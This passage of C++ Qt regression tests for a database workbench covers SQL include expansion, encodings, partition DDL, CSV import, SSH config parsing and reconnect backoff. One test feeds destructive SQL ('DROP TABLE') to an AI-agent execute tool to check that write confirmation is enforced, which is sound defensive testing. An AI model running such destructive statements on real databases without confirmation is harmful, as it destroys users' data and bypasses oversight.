        const auto filteredDel = quesail::assessAgentSqlWriteRisk(quesail::DatabaseKind::MySQL, QStringLiteral("DELETE FROM users WHERE id = 7;"));
        QCOMPARE(filteredDel.level, quesail::AgentSqlWriteRisk::LowWrite);
        QVERIFY(!filteredDel.requiresConfirmation);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString workspace = dir.filePath(QStringLiteral("store.sqlite"));
        const QString targetDbPath = dir.filePath(QStringLiteral("target.sqlite"));
        {
            QFile dbFile(targetDbPath);
            QVERIFY(dbFile.open(QIODevice::WriteOnly));
            dbFile.close();
        }
        quesail::ConnectionProfile profile;
        profile.id = QStringLiteral("mcp_confirm_sqlite");
        profile.name = QStringLiteral("MCP Confirm Test");
        profile.driver = quesail::DatabaseKind::SQLite;
        profile.database = targetDbPath;
        quesail::ProfileStore(workspace).save({profile});

        QJsonObject policy = quesail::loadAgentPolicy(workspace);
        quesail::setAgentPermission(policy, profile, quesail::AgentPermission::FullAccess);
        quesail::setAgentRequireWriteConfirmation(policy, true);
        quesail::saveAgentPolicy(workspace, policy);
        QVERIFY(quesail::agentRequireWriteConfirmation(quesail::loadAgentPolicy(workspace)));

        const auto blocked = quesail::runAgentTool(
            workspace, QStringLiteral("quesail_execute"),
            {{"connection", profile.id}, {"sql", QStringLiteral("CREATE TABLE t1(id INT); DROP TABLE t1;")}});
        QCOMPARE(blocked.code, QStringLiteral("CONFIRMATION_REQUIRED"));

        const auto confirmed = quesail::runAgentTool(
            workspace, QStringLiteral("quesail_execute"),
            {{"connection", profile.id},
             {"sql", QStringLiteral("CREATE TABLE t1(id INT); INSERT INTO t1 VALUES (1); DROP TABLE t1;")},
             {"confirmed", true}});
        QVERIFY2(confirmed, qPrintable(confirmed.message));
    }

    // U6 (#11043): Recursive SQL file include expansion (SOURCE / \i / @) & cycle/depth guards
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QDir root(dir.path());
        QVERIFY(root.mkpath(QStringLiteral("sub")));

        auto writeFile = [](const QString &path, const QString &text) {
            QFile f(path);
            QVERIFY(f.open(QIODevice::WriteOnly | QIODevice::Text));
            f.write(text.toUtf8());
        };
        writeFile(root.filePath(QStringLiteral("leaf.sql")), QStringLiteral("INSERT INTO items VALUES (1);\n"));
        writeFile(root.filePath(QStringLiteral("sub/child.sql")),
                  QStringLiteral("\\ir ../leaf.sql\nINSERT INTO items VALUES (2);\n"));
        writeFile(root.filePath(QStringLiteral("main.sql")),
                  QStringLiteral("SOURCE sub/child.sql;\n@leaf.sql\nSELECT 1;\n"));

        const auto expanded = quesail::expandSqlFileIncludes(root.filePath(QStringLiteral("main.sql")));
        QVERIFY(expanded.sql.contains(QStringLiteral("INSERT INTO items VALUES (1);")));
        QVERIFY(expanded.sql.contains(QStringLiteral("INSERT INTO items VALUES (2);")));
        QCOMPARE(expanded.includedFiles.size(), 2);

        writeFile(root.filePath(QStringLiteral("cyc_a.sql")), QStringLiteral("SOURCE cyc_b.sql;\n"));
        writeFile(root.filePath(QStringLiteral("cyc_b.sql")), QStringLiteral("\\i cyc_a.sql\n"));
        bool threwCycle = false;
        try {
            quesail::expandSqlFileIncludes(root.filePath(QStringLiteral("cyc_a.sql")));
        } catch (const std::exception &) {
            threwCycle = true;
        }
        QVERIFY(threwCycle);
    }
}

void WorkbenchRegressionTest::testSprintUBugFixesAndRegressions() {
    // U7 (#15391): Vastbase / PostgreSQL GB18030 & GBK encoding normalization + codec roundtrip
    {
        QCOMPARE(quesail::normalizePostgresClientEncoding(QStringLiteral("utf8mb4")), QStringLiteral("UTF8"));
        QCOMPARE(quesail::normalizePostgresClientEncoding(QStringLiteral("cp936")), QStringLiteral("GBK"));
        QCOMPARE(quesail::normalizePostgresClientEncoding(QStringLiteral("gb18030")), QStringLiteral("GB18030"));
        QCOMPARE(quesail::normalizePostgresClientEncoding(QStringLiteral("gb2312")), QStringLiteral("EUC_CN"));

        const QString sample = QStringLiteral("测试Vastbase中文编码");
        const QByteArray encodedGb18030 = quesail::encodeClientText(QStringLiteral("GB18030"), sample);
        QCOMPARE(quesail::decodeClientText(QStringLiteral("GB18030"), encodedGb18030), sample);
        const QByteArray encodedGbk = quesail::encodeClientText(QStringLiteral("GBK"), QStringLiteral("中文GBK"));
        QCOMPARE(quesail::decodeClientText(QStringLiteral("GBK"), encodedGbk), QStringLiteral("中文GBK"));
    }

    // U8 (#15483): Oracle long-running anonymous block timeout 0 / overflow handling
    {
        QCOMPARE(quesail::effectiveOracleCallTimeoutMs(0), quint32(0));
        QCOMPARE(quesail::effectiveOracleCallTimeoutMs(-10), quint32(0));
        QCOMPARE(quesail::effectiveOracleCallTimeoutMs(120), quint32(120000));
        QCOMPARE(quesail::effectiveOracleCallTimeoutMs(5000000), std::numeric_limits<quint32>::max());
    }

    // U9 (#16605): macOS .local mDNS hostname short-TTL DNS cache
    {
        QVERIFY(quesail::isMdnsLocalHostname(QStringLiteral("pg-dev.local")));
        QVERIFY(quesail::isMdnsLocalHostname(QStringLiteral("MacStudio.LOCAL.")));
        QVERIFY(!quesail::isMdnsLocalHostname(QStringLiteral("db.example.com")));
        QVERIFY(!quesail::isMdnsLocalHostname(QStringLiteral(".local")));

        quesail::invalidateCachedHostAddress();
        QCOMPARE(quesail::cachedHostAddressLookup(QStringLiteral("127.0.0.1")), QStringList{QStringLiteral("127.0.0.1")});

        quesail::seedCachedHostAddressForTest(QStringLiteral("nas-db.local"),
                                              QStringList{QStringLiteral("192.168.10.25")}, 30000);
        QCOMPARE(quesail::cachedHostAddressLookup(QStringLiteral("NAS-DB.local.")),
                 QStringList{QStringLiteral("192.168.10.25")});

        quesail::seedCachedHostAddressForTest(QStringLiteral("expired-host.invalid"),
                                              QStringList{QStringLiteral("10.0.0.9")}, 0);
        QVERIFY(!quesail::cachedHostAddressLookup(QStringLiteral("expired-host.invalid"))
                     .contains(QStringLiteral("10.0.0.9")));
        quesail::invalidateCachedHostAddress(QStringLiteral("nas-db.local"));
    }

    // U10 (#15064): Deeply nested SQL anti-freeze guard in editor live diagnostics
    {
        QString deepSql = QStringLiteral("SELECT ");
        for (int i = 0; i < 60; ++i)
            deepSql += QLatin1Char('(');
        deepSql += QStringLiteral("1");
        for (int i = 0; i < 60; ++i)
            deepSql += QLatin1Char(')');
        QVERIFY(SqlDiagnosticController::computeMaxSqlParenNestingDepth(deepSql) >= 60);

        const QString stringParens = QStringLiteral("SELECT '") + QString(70, QLatin1Char('(')) + QStringLiteral("'");
        QCOMPARE(SqlDiagnosticController::computeMaxSqlParenNestingDepth(stringParens), 0);

        const auto cancel = std::make_shared<std::atomic_bool>(false);
        const auto res = checkEditorSql(deepSql, quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("app"), cancel);
        QVERIFY(res.status.contains(QString::number(SqlDiagnosticController::maxLiveDiagnosticNestingDepth)));
        QVERIFY(res.diagnostics.isEmpty());
    }

    // U11 (#14137): MySQL partitioned table DDL preservation & fallback clause builder
    {
        const QString rawDdl = QStringLiteral(
            "CREATE TABLE `events` (\n"
            "  `id` bigint NOT NULL,\n"
            "  `created_at` int NOT NULL\n"
            ") ENGINE=InnoDB\n"
            "/*!50100 PARTITION BY RANGE (`created_at`)\n"
            "(PARTITION p2025 VALUES LESS THAN (2026),\n"
            " PARTITION pmax VALUES LESS THAN MAXVALUE) */;");
        const QString extracted = quesail::extractMySqlPartitionClause(rawDdl);
        QVERIFY(extracted.startsWith(QStringLiteral("PARTITION BY RANGE"), Qt::CaseInsensitive));
        QVERIFY(!extracted.contains(QStringLiteral("/*!50100")));
        QVERIFY(!extracted.endsWith(QStringLiteral("*/")));

        const QString strippedDdl = QStringLiteral(
            "CREATE TABLE `events` (\n  `id` bigint NOT NULL\n) ENGINE=InnoDB;");
        const QString merged = quesail::ensureMySqlPartitionClauseInDdl(strippedDdl, rawDdl, {});
        QVERIFY(merged.contains(QStringLiteral("PARTITION BY RANGE")));
        QVERIFY(merged.endsWith(QLatin1Char(';')));

        quesail::TablePartitionInfo p1, p2;
        p1.name = QStringLiteral("p0");
        p1.partitioningType = QStringLiteral("RANGE");
        p1.highValue = QStringLiteral("1000");
        p2.name = QStringLiteral("pmax");
        p2.partitioningType = QStringLiteral("RANGE");
        p2.highValue = QStringLiteral("MAXVALUE");
        const QString fallback = quesail::buildMySqlPartitionClauseFallback({p1, p2}, QStringLiteral("`id`"));
        QVERIFY(fallback.contains(QStringLiteral("PARTITION BY RANGE (`id`)")));
        QVERIFY(fallback.contains(QStringLiteral("VALUES LESS THAN (1000)")));
        QVERIFY(fallback.contains(QStringLiteral("VALUES LESS THAN MAXVALUE")));
    }

    // U12 (#15815): Workspace top tab bar quick filter box & tab matching
    {
        QVERIFY(quesail::ui::WorkspaceTabs::matchesTabFilter(QStringLiteral("prod · orders_report"), QStringLiteral("orders")));
        QVERIFY(quesail::ui::WorkspaceTabs::matchesTabFilter(QStringLiteral("prod · orders_report"), QStringLiteral("prod report")));
        QVERIFY(!quesail::ui::WorkspaceTabs::matchesTabFilter(QStringLiteral("prod · orders_report"), QStringLiteral("billing")));

        quesail::ui::WorkspaceTabs tabs;
        tabs.resize(1100, 300);
        tabs.insertWorkspace(new QWidget, QIcon(), QStringLiteral("query_alpha"));
        tabs.insertWorkspace(new QWidget, QIcon(), QStringLiteral("orders_daily"));
        tabs.insertWorkspace(new QWidget, QIcon(), QStringLiteral("orders_monthly"));

        tabs.setTabFilterText(QStringLiteral("orders"));
        QCOMPARE(tabs.tabFilterText(), QStringLiteral("orders"));
        QVERIFY(!tabs.isTabVisible(0));
        QVERIFY(tabs.isTabVisible(1));
        QVERIFY(tabs.isTabVisible(2));

        tabs.setTabFilterText(QString());
        QVERIFY(tabs.isTabVisible(0));
        QVERIFY(tabs.isTabVisible(1));
        QVERIFY(tabs.isTabVisible(2));
    }
}

void WorkbenchRegressionTest::testSprintVFeatures() {
    // V1 (dbeaver#4250 + dbeaver#5693): Data dictionary Markdown/HTML + batch multi-object DDL export
    {
        quesail::TableDefinition t1;
        t1.node.kind = QStringLiteral("table");
        t1.node.schema = QStringLiteral("sales");
        t1.node.object = QStringLiteral("orders");
        t1.engine = QStringLiteral("InnoDB");
        t1.comment = QStringLiteral("订单主表 | 核心");
        quesail::TableColumn c1, c2;
        c1.name = QStringLiteral("id");
        c1.type = QStringLiteral("bigint");
        c1.nullable = false;
        c1.primaryKey = 1;
        c1.autoIncrement = true;
        c1.comment = QStringLiteral("主键");
        c2.name = QStringLiteral("status");
        c2.type = QStringLiteral("varchar(32)");
        c2.defaultExpression = QStringLiteral("'NEW'");
        c2.comment = QStringLiteral("状态 | 枚举");
        t1.columns = {c1, c2};

        const QString md = quesail::formatDataDictionaryMarkdown({t1}, QStringLiteral("交易域数据字典"));
        QVERIFY(md.contains(QStringLiteral("# 交易域数据字典")));
        QVERIFY(md.contains(QStringLiteral("sales.orders")));
        QVERIFY(md.contains(QStringLiteral("订单主表 \\| 核心")));
        QVERIFY(md.contains(QStringLiteral("状态 \\| 枚举")));

        const QString html = quesail::formatDataDictionaryHtml({t1}, QStringLiteral("Dict <v1>"));
        QVERIFY(html.contains(QStringLiteral("&lt;v1&gt;")));
        QVERIFY(html.contains(QStringLiteral("sales.orders")));

        const QString batch = quesail::formatBatchObjectsDdl(
            {{QStringLiteral("orders"), QStringLiteral("CREATE TABLE orders(id INT)")},
             {QStringLiteral("items"), QStringLiteral("CREATE TABLE items(id INT);")}},
            true);
        QVERIFY(batch.contains(QStringLiteral("-- Object: orders")));
        QVERIFY(batch.contains(QStringLiteral("CREATE TABLE orders(id INT);")));
        QVERIFY(batch.contains(QStringLiteral("-- Object: items")));
    }

    // V2 (dbeaver#17817): SqlEditor Ctrl/Cmd+Wheel font zoom & Ctrl/Cmd+0 reset
    {
        SqlEditor editor;
        editor.applyPreferences(12, 4, false, true, 1, 150, 1.0);
        QCOMPARE(editor.currentFontPointSize(), 12);
        QCOMPARE(editor.zoomFontBySteps(2), 14);
        QCOMPARE(editor.currentFontPointSize(), 14);
        QCOMPARE(editor.zoomFontBySteps(100), 32);
        QCOMPARE(editor.zoomFontBySteps(-100), 8);
        editor.resetFontZoom();
        QCOMPARE(editor.currentFontPointSize(), 12);
    }

    // V3 & V7 (beekeeper#1679 + pgadmin4#7890): defaultQueryRunCurrent & confirmBeforeExit persistence + QueryPane wiring
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("app.json"));
        ApplicationSettings saved;
        saved.defaultQueryRunCurrent = true;
        saved.confirmBeforeExit = true;
        saveApplicationSettings(settingsPath, saved);

        const ApplicationSettings loaded = loadApplicationSettings(settingsPath);
        QVERIFY(loaded.defaultQueryRunCurrent);
        QVERIFY(loaded.confirmBeforeExit);

        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("v3_sqlite");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        QueryPane qp({sqlite}, quesail::WorkspaceTabKind::Query);
        QVERIFY(!qp.defaultQueryRunCurrent());
        qp.setDefaultQueryRunCurrent(true);
        QVERIFY(qp.defaultQueryRunCurrent());
    }

    // V4 (Sequel-Ace#1622): Remember last result export format filter
    {
        QSettings exportFilterSettings;
        const bool hadFilter = exportFilterSettings.contains(QStringLiteral("exports/lastResultFormatFilter"));
        const QVariant prevFilter = exportFilterSettings.value(QStringLiteral("exports/lastResultFormatFilter"));
        const auto restoreFilter = qScopeGuard([&] {
            if (hadFilter)
                exportFilterSettings.setValue(QStringLiteral("exports/lastResultFormatFilter"), prevFilter);
            else
                exportFilterSettings.remove(QStringLiteral("exports/lastResultFormatFilter"));
        });
        const QString available = QStringLiteral("CSV (*.csv);;JSON (*.json);;Excel (*.xlsx);;Markdown (*.md)");
        quesail::ui::saveLastResultExportFilter(QStringLiteral("Markdown (*.md)"));
        QCOMPARE(quesail::ui::loadLastResultExportFilter(available), QStringLiteral("Markdown (*.md)"));
        QCOMPARE(quesail::ui::loadLastResultExportFilter(QStringLiteral("CSV (*.csv);;JSON (*.json)")),
                 QStringLiteral("CSV (*.csv)"));
    }

    // V5 (Sequel-Ace#290): DataPane "View Current SQL" preview SQL generation
    {
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("v5_sql");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.database = QStringLiteral("main");
        tbl.name = tbl.object = QStringLiteral("invoices");
        quesail::QueryService service;
        DataPane pane(sqlite, tbl, service, [sqlite] { return sqlite; });

        quesail::DataPageResult page;
        quesail::TableColumn c1, c2;
        c1.name = QStringLiteral("id");
        c1.type = QStringLiteral("INTEGER");
        c1.primaryKey = 1;
        c2.name = QStringLiteral("customer");
        c2.type = QStringLiteral("TEXT");
        page.schema.exists = true;
        page.schema.node = tbl;
        page.schema.columns = {c1, c2};
        page.result.columns = {QStringLiteral("id"), QStringLiteral("customer")};
        page.request.pageSize = 250;
        pane.acceptPage(page);
        pane.linkColumnToFilterBar(1, QStringLiteral("Acme"));
        const QString previewSql = pane.buildPreviewSelectSql();
        QVERIFY(previewSql.contains(QStringLiteral("SELECT")));
        QVERIFY(previewSql.contains(QStringLiteral("invoices")));
        QVERIFY(previewSql.contains(QStringLiteral("LIMIT 250")));

        page.request.filters = {{"id", quesail::DataFilter::AtLeast, 42},
                                {"customer", quesail::DataFilter::StartsWith, "O'Brien_10%"}};
        page.request.matchAny = true;
        page.request.order = {{"customer", true}, {"id", false}};
        pane.acceptPage(page);
        const auto combined = pane.buildPreviewSelectSql();
        QVERIFY2(combined.contains(">= '42' OR "), qPrintable(combined));
        QVERIFY2(combined.contains("LIKE 'O''Brien!_10!%%' ESCAPE '!'"), qPrintable(combined));
        QVERIFY2(combined.endsWith(QStringLiteral(R"(ORDER BY "customer" DESC, "id" ASC LIMIT 250)")), qPrintable(combined));
    }

    // V6 (TablePlus#2791): Multi-CSV batch selection banner formatting
    {
        QCOMPARE(ImportWizardDialog::formatImportBatchBanner({}),
                 QStringLiteral("当前数据源：尚未选择导入文件"));
        const QString multi = ImportWizardDialog::formatImportBatchBanner(
            {QStringLiteral("/tmp/part_01.csv"), QStringLiteral("/tmp/part_02.csv"), QStringLiteral("/tmp/part_03.csv")});
        QVERIFY(multi.contains(QStringLiteral("3")));
        QVERIFY(multi.contains(QStringLiteral("part_01.csv")));
    }
}

void WorkbenchRegressionTest::testSprintVBugFixesAndRegressions() {
    // V8 (primary-mirror#8097): Column fill rate, null rate, distinct cardinality, median & top values
    {
        quesail::QueryResult res;
        res.columns = {QStringLiteral("amount"), QStringLiteral("region")};
        res.rows = {
            {10, QStringLiteral("east")},
            {QVariant{}, QStringLiteral("west")},
            {30, QStringLiteral("east")},
            {20, QStringLiteral("north")},
            {40, QVariant{}},
        };

        const auto prof = quesail::computeColumnProfile(res, 0, 3);
        QCOMPARE(prof.columnName, QStringLiteral("amount"));
        QCOMPARE(prof.totalRows, qint64(5));
        QCOMPARE(prof.nonNullCount, qint64(4));
        QCOMPARE(prof.nullCount, qint64(1));
        QVERIFY(std::abs(prof.fillRatePercent - 80.0) < 1e-6);
        QVERIFY(std::abs(prof.nullRatePercent - 20.0) < 1e-6);
        QCOMPARE(prof.distinctCount, qint64(4));
        QVERIFY(prof.hasNumeric);
        QCOMPARE(prof.numericCount, qint64(4));
        QVERIFY(std::abs(prof.sum - 100.0) < 1e-6);
        QVERIFY(std::abs(prof.average - 25.0) < 1e-6);
        QVERIFY(std::abs(prof.median - 25.0) < 1e-6);

        const auto reg = quesail::computeColumnProfile(res, 1, 2);
        QCOMPARE(reg.topValues.size(), 2);
        QCOMPARE(reg.topValues.first().displayValue, QStringLiteral("east"));
        QCOMPARE(reg.topValues.first().count, qint64(2));
    }

    // V9 (primary-mirror#17013): HTTP self-signed TLS verify mode & 308 redirect diagnostic
    {
        QCOMPARE(quesail::native::HttpJsonTransport::effectiveHttpPeerVerifyMode(quesail::SslVerification::Encryption),
                 QSslSocket::VerifyNone);
        QCOMPARE(quesail::native::HttpJsonTransport::effectiveHttpPeerVerifyMode(quesail::SslVerification::CertificateAuthority),
                 QSslSocket::VerifyPeer);
        QCOMPARE(quesail::native::HttpJsonTransport::effectiveHttpPeerVerifyMode(quesail::SslVerification::Identity),
                 QSslSocket::VerifyPeer);

        quesail::ConnectionProfile es;
        es.driver = quesail::DatabaseKind::Elasticsearch;
        es.host = QStringLiteral("127.0.0.1");
        es.port = 9200;
        es.tls = true;
        es.ssl.verification = quesail::SslVerification::Encryption;
        quesail::native::HttpJsonTransport transport(es);
        QVERIFY(!transport.verifiesPeer());

        const QString err = quesail::native::HttpJsonTransport::formatHttpRedirectError(
            308, QByteArrayLiteral("https://es-internal:9200/"));
        QVERIFY(err.contains(QStringLiteral("308")));
        QVERIFY(err.contains(QStringLiteral("https://es-internal:9200/")));
    }

    // V10 (HeidiSQL#2683 + dbeaver#34071): BINARY(16) UUID literal & multi-target database script execution
    {
        const QString uuidStr = QStringLiteral("550e8400-e29b-41d4-a716-446655440000");
        QCOMPARE(quesail::formatBinaryUuidWhereLiteral(uuidStr, QStringLiteral("BINARY(16)"), quesail::DatabaseKind::MySQL),
                 QStringLiteral("X'550E8400E29B41D4A716446655440000'"));
        QCOMPARE(quesail::formatBinaryUuidWhereLiteral(uuidStr, QStringLiteral("BYTEA"), quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("'\\x550e8400e29b41d4a716446655440000'::bytea"));
        QCOMPARE(quesail::formatBinaryUuidWhereLiteral(uuidStr, QStringLiteral("BINARY(16)"), quesail::DatabaseKind::SQLServer),
                 QStringLiteral("0x550E8400E29B41D4A716446655440000"));

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbA = dir.filePath(QStringLiteral("db_a.sqlite"));
        const QString dbB = dir.filePath(QStringLiteral("db_b.sqlite"));
        for (const QString &p : {dbA, dbB}) {
            QFile f(p);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.close();
        }
        quesail::ConnectionProfile base;
        base.id = QStringLiteral("v10_multi");
        base.driver = quesail::DatabaseKind::SQLite;
        quesail::MultiTargetScriptTask task;
        task.sql = QStringLiteral("CREATE TABLE t(id INTEGER PRIMARY KEY); INSERT INTO t VALUES (42);");
        task.targetDatabases = {dbA, dbB};
        task.transaction = true;
        QVector<quesail::TaskProgress> updates;
        const auto report = quesail::executeMultiTargetSqlScript(base, task, {
            quesail::cancellation(), [&](const auto &progress) { updates.push_back(progress); }});
        QCOMPARE(updates.size(), 3);
        for (int i = 0; i < updates.size(); ++i) {
            QCOMPARE(updates.at(i).done, qint64(i));
            QCOMPARE(updates.at(i).total, qint64(2));
            QCOMPARE(updates.at(i).unit, quesail::TaskUnit::Items);
        }
        QCOMPARE(report.totalTargets, 2);
        QCOMPARE(report.succeededTargets, 2);
        QCOMPARE(report.failedTargets, 0);
        QVERIFY(!report.cancelled);
        QCOMPARE(report.outcomes.size(), 2);
        QCOMPARE(report.outcomes.at(0).statementsSucceeded, 2);
        QCOMPARE(report.outcomes.at(1).statementsSucceeded, 2);
    }
}

void WorkbenchRegressionTest::testSprintWFeatures() {
    // W1 (dbeaver#4979): ZLIB compressed BLOB detection & bounded inflate preview
    {
        const QByteArray payload = QByteArrayLiteral("{\"service\":\"orders\",\"count\":42,\"status\":\"ok\"}");
        const QByteArray zlibStream = qCompress(payload).mid(4);
        const auto decompressed = quesail::decompressBlobPayload(zlibStream, 4096);
        QVERIFY(decompressed.decompressed);
        QCOMPARE(decompressed.algorithm, QStringLiteral("ZLIB"));
        QCOMPARE(decompressed.data, payload);

        const auto inspected = quesail::inspectCellValue(zlibStream, QStringLiteral("BLOB"));
        QCOMPARE(inspected.kind, quesail::CellContentKind::Json);
        QVERIFY(inspected.extraMeta.contains(QStringLiteral("ZLIB")));
        QVERIFY(inspected.formattedText.contains(QStringLiteral("\"service\"")));
    }

    // W2 & W3 (dbeaver#35020 + TablePlus#1523): Quoted empty string vs unquoted NULL + European comma decimals
    {
        const auto cells = ImportWizardDialog::parseCsvLineWithQuotes(
            QStringLiteral("1,\"\",,\"1.234,56\",NULL"), QLatin1Char(','));
        QCOMPARE(cells.size(), 5);
        QVERIFY(!cells.at(0).quoted);
        QVERIFY(cells.at(1).quoted);
        QCOMPARE(ImportWizardDialog::resolveImportedCellValue(cells.at(1), true, false).toString(), QStringLiteral(""));
        QVERIFY(!cells.at(2).quoted);
        QVERIFY(ImportWizardDialog::resolveImportedCellValue(cells.at(2), true, false).isNull());
        QVERIFY(ImportWizardDialog::resolveImportedCellValue(cells.at(4), true, false).isNull());

        QCOMPARE(ImportWizardDialog::normalizeEuropeanDecimal(
                     QStringLiteral("1.234,56"), QStringLiteral("DECIMAL(10,2)"), true).toString(),
                 QStringLiteral("1234.56"));
        QCOMPARE(ImportWizardDialog::normalizeEuropeanDecimal(
                     QStringLiteral("-12,5"), QStringLiteral("DOUBLE"), true).toString(),
                 QStringLiteral("-12.5"));
        QCOMPARE(ImportWizardDialog::normalizeEuropeanDecimal(
                     QStringLiteral("12,34"), QStringLiteral("VARCHAR(32)"), true).toString(),
                 QStringLiteral("12,34"));
    }

    // W4 (dbeaver#42695): Data Editor initial focus setting persistence & DataPane widget selection
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.dataEditorInitialFocus = QStringLiteral("filter");
        saveApplicationSettings(settingsPath, saved);
        QCOMPARE(loadApplicationSettings(settingsPath).dataEditorInitialFocus, QStringLiteral("filter"));

        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("w4_focus");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.database = QStringLiteral("main");
        tbl.name = tbl.object = QStringLiteral("items");
        quesail::QueryService service;
        DataPane pane(sqlite, tbl, service, [sqlite] { return sqlite; });
        pane.setInitialFocusMode(QStringLiteral("filter"));
        QCOMPARE(pane.initialFocusMode(), QStringLiteral("filter"));
        QCOMPARE(pane.preferredInitialFocusWidget()->objectName(), QStringLiteral("dataFilterValue"));
        pane.setInitialFocusMode(QStringLiteral("grid"));
        QCOMPARE(pane.preferredInitialFocusWidget()->objectName(), QStringLiteral("dataGrid"));
    }

    // W5 & W8 (HeidiSQL#116 + dbeaver#36898 + Sequel-Ace#152): Record form extraction & universal grid match finder
    {
        ResultModel model;
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("doc"), QStringLiteral("html_note")};
        res.columnTypes = {QStringLiteral("INT"), QStringLiteral("JSON"), QStringLiteral("TEXT")};
        res.rows = {
            {1, QStringLiteral("{\"a\":1}"), QStringLiteral("<div>Hello Acme</div>")},
            {2, QStringLiteral("{\"a\":2}"), QStringLiteral("acme plain")},
        };
        model.setResult(res);
        model.setColumnComments({QStringLiteral("编号"), QStringLiteral("文档"), QStringLiteral("说明")});

        const auto fields = quesail::ui::extractRecordFormFields(&model, 0);
        QCOMPARE(fields.size(), 3);
        QCOMPARE(fields.at(0).comment, QStringLiteral("编号"));
        QVERIFY(fields.at(1).isJson);
        QVERIFY(fields.at(2).isHtml);

        const auto ciMatches = quesail::ui::findGridMatches(&model, QStringLiteral("acme"), false, false);
        QCOMPARE(ciMatches.size(), 2);
        QCOMPARE(ciMatches.at(0).row, 0);
        QCOMPARE(ciMatches.at(0).column, 2);
        const auto exactMatches = quesail::ui::findGridMatches(&model, QStringLiteral("1"), false, true);
        QCOMPARE(exactMatches.size(), 1);
    }
}

void WorkbenchRegressionTest::testSprintWBugFixesAndRegressions() {
    // W6 (dbeaver#21394): Parse ~/.ssh/config Host aliases with Include expansion & wildcards skipped
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QDir root(dir.path());
        QFile inc(root.filePath(QStringLiteral("prod.conf")));
        QVERIFY(inc.open(QIODevice::WriteOnly | QIODevice::Text));
        inc.write("Host prod-db\n  HostName 10.20.30.40\n  User ops\n  Port 2222\n  ProxyJump bastion\n");
        inc.close();

        const QString cfg = QStringLiteral(
            "Include prod.conf\n"
            "\n"
            "Host *\n"
            "  ServerAliveInterval 60\n"
            "\n"
            "Host staging-db\n"
            "  HostName 10.10.0.8\n"
            "  User deploy # inline comment\n"
            "  IdentityFile ~/.ssh/id_ed25519\n");

        const auto hosts = quesail::parseOpenSshConfigHosts(cfg, dir.path());
        QCOMPARE(hosts.size(), 2);
        QCOMPARE(hosts.at(0).alias, QStringLiteral("prod-db"));
        QCOMPARE(hosts.at(0).hostName, QStringLiteral("10.20.30.40"));
        QCOMPARE(hosts.at(0).user, QStringLiteral("ops"));
        QCOMPARE(hosts.at(0).port, 2222);
        QCOMPARE(hosts.at(0).proxyJump, QStringLiteral("bastion"));
        QCOMPARE(hosts.at(1).alias, QStringLiteral("staging-db"));
        QCOMPARE(hosts.at(1).user, QStringLiteral("deploy"));
        QVERIFY(hosts.at(1).identityFile.endsWith(QStringLiteral(".ssh/id_ed25519")));
    }

    // W7 (dbeaver#18799 + beekeeper#799 + ardm#1205): Connection group ensure / move / rename / orphan-safe delete
    {
        quesail::WorkspaceProfiles ws;
        quesail::ConnectionProfile p;
        p.id = QStringLiteral("c1");
        p.name = QStringLiteral("MainDB");
        ws.connections = {p};

        const QString gid = quesail::ensureConnectionGroup(ws, QStringLiteral("Production"));
        QVERIFY(!gid.isEmpty());
        QCOMPARE(quesail::ensureConnectionGroup(ws, QStringLiteral("production")), gid);
        QVERIFY(quesail::moveConnectionToGroup(ws, QStringLiteral("c1"), gid));
        QCOMPARE(ws.connections.first().groupId, gid);
        QVERIFY(!quesail::moveConnectionToGroup(ws, QStringLiteral("c1"), QStringLiteral("nonexistent")));
        QVERIFY(quesail::renameConnectionGroup(ws, gid, QStringLiteral("Prod Cluster")));
        QCOMPARE(ws.groups.first().name, QStringLiteral("Prod Cluster"));
        QVERIFY(quesail::removeConnectionGroup(ws, gid));
        QVERIFY(ws.groups.isEmpty());
        QCOMPARE(ws.connections.first().groupId, QString());
    }

    // W9 (beekeeper#389 + dbeaver#6903): Transient disconnect detection & exponential reconnect backoff
    {
        QVERIFY(quesail::isTransientDisconnectError(QStringLiteral("MySQL server has gone away")));
        QVERIFY(quesail::isTransientDisconnectError(QStringLiteral("ORA-03113: end-of-file on communication channel")));
        QVERIFY(quesail::isTransientDisconnectError(QStringLiteral("server closed the connection unexpectedly")));
        QVERIFY(!quesail::isTransientDisconnectError(QStringLiteral("syntax error at or near \"FROM\"")));
        QVERIFY(!quesail::isTransientDisconnectError(QStringLiteral("Access denied for user 'root'")));

        QCOMPARE(quesail::computeReconnectBackoffMs(1, 500, 15000), 500);
        QCOMPARE(quesail::computeReconnectBackoffMs(2, 500, 15000), 1000);
        QCOMPARE(quesail::computeReconnectBackoffMs(4, 500, 15000), 4000);
        QCOMPARE(quesail::computeReconnectBackoffMs(10, 500, 15000), 15000);
    }

    // W10 (primary-mirror#17014 + #5204 + #16150): Indented IN whitespace collapse, Base64 UTF-8 decode, exact decimal text
    {
        const QString indented = QStringLiteral(
            "SELECT * FROM t WHERE id IN (\n    1,\n    2,\n    3\n) AND note = 'keep(\n  newlines\n)'");
        const QString normalized = quesail::normalizeIndentedInListSql(indented);
        QVERIFY(normalized.contains(QStringLiteral("IN (1, 2, 3)")));
        QVERIFY(normalized.contains(QStringLiteral("'keep(\n  newlines\n)'")));

        bool decodedOk = false;
        QCOMPARE(quesail::decodeBase64IfPrintableUtf8(QByteArrayLiteral("5Lit5paH5rWL6K+V"), &decodedOk),
                 QStringLiteral("中文测试"));
        QVERIFY(decodedOk);
        bool binaryOk = true;
